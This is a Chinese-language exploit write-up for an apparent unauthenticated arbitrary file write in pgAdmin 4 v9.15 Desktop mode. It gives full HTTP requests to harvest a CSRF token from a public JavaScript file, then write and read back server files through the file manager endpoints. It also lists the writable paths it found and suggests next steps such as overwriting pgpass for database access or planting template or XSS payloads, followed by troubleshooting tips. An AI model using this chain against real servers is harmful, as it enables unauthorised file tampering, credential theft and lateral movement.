# pgAdmin 4 v9.15 Desktop 模式 未授权任意文件写入

## 0. 指纹与前置
无鉴权即可访问首页与静态 JS，基本可判定 Desktop 模式：

```
GET /                       -> 200（login 页或直接进入 panel）
GET /browser/js/utils.js?ver=91500 -> 200 application/javascript
```

utils.js 是公开静态资源，但正文里渲染了当前会话的 CSRF token：
```
pgAdmin['csrf_token_header'] = 'X-pgA-CSRFToken';
pgAdmin['csrf_token'] = 'IjRiMmY5...(签名 token)';
```
服务端 CSRF 只防跨站、不做认证，所以“拿 token”这一步不需要任何凭据。

上下文确认（强烈建议先做）：
```
GET /about/  Accept: application/json
-> 200 {"data":{"app_mode":"Desktop","admin":true,"current_user":"pgadmin4@pgadmin.org",...}}
```
`app_mode=Desktop` + `admin:true` 是本链成立的核心判据。

## 1. 实测报文

### 1.1 取 token（同时下发 pga4_session）
```
GET /browser/js/utils.js?ver=91500 HTTP/1.1
Host: TARGET:5050
```
响应头 `Set-Cookie: pga4_session=<sid>`；正文含 csrf_token_header / csrf_token。

### 1.2 未授权任意文件写入
```
POST /file_manager/save_file/ HTTP/1.1
Host: TARGET:5050
Cookie: pga4_session=<sid>
X-pgA-CSRFToken: <token>
Content-Type: application/json

{"file_name":"/tmp/pgtest_probe.txt","file_content":"HELLO_WRITE_TEST_456"}
```
```
HTTP/1.1 200 OK
{"success":1,"data":{"status":true}}
```

### 1.3 回读确证
```
POST /file_manager/load_file/ HTTP/1.1
Cookie: pga4_session=<sid>
X-pgA-CSRFToken: <token>
Content-Type: application/json

{"file_name":"/tmp/pgtest_probe.txt"}
```
```
HTTP/1.1 200 OK
HELLO_WRITE_TEST_456
```
回读内容与提交完全一致 → 写入真实落地。

## 2. 权限边界（实测）
进程身份：
```
/proc/self/status  Uid: 5050 5050 5050 5050
CapEff: 0x400   # 仅 NET_BIND_SERVICE
```
可写（均返回 success:1）：
```
/tmp
/var/lib/pgadmin
/pgadmin4/pgadmin
/pgadmin4/pgadmin/templates
/pgadmin4/pgadmin/browser/templates/browser/js
```
不可写：
```
/pgadmin4/__artex_probe.txt  -> Permission denied（/pgadmin4 属 root）
```
结论：以 pgadmin 用户身份任意写“可写路径”，不是 root 任意写。要拿代码执行还需跨过 uid 边界或找到应用层加载点。

## 3. 高价值落点与后续验证方向（未实测，勿当结论）
- 覆盖 `/var/lib/pgadmin/storage/<u>_<d>/pgpass` 或相关配置 → 配合已泄露的 pgadmin4.db 横向连数据库；
- 写入 `/pgadmin4/pgadmin/browser/templates/browser/js/` 后，若存在模板热加载/重渲染，可能形成服务端模板注入或前端 XSS（需重启或缓存刷新，单独验证）；
- 写 `/tmp` 下脚本：需另找执行入口（cron、应用调用），当前 capability 下不能直接提权；
- 与同实例的未授权文件读（/file_manager/load_file/）配合，先读配置再写覆盖，形成完整读写原语。

## 4. 排错
- 403/400：token 与 pga4_session 不配套（换了 jar 或并发请求），重取 token；
- 401 / 跳登录：非 Desktop 模式（app_mode=Server），本链不成立；
- success:0 / Permission denied：目标路径属 root 或其他用户，换可写目录；
- file_name 必须绝对路径且父目录存在；
- 只信回读：save_file 的 success:1 不足以证明落地，必须 load_file 校验。
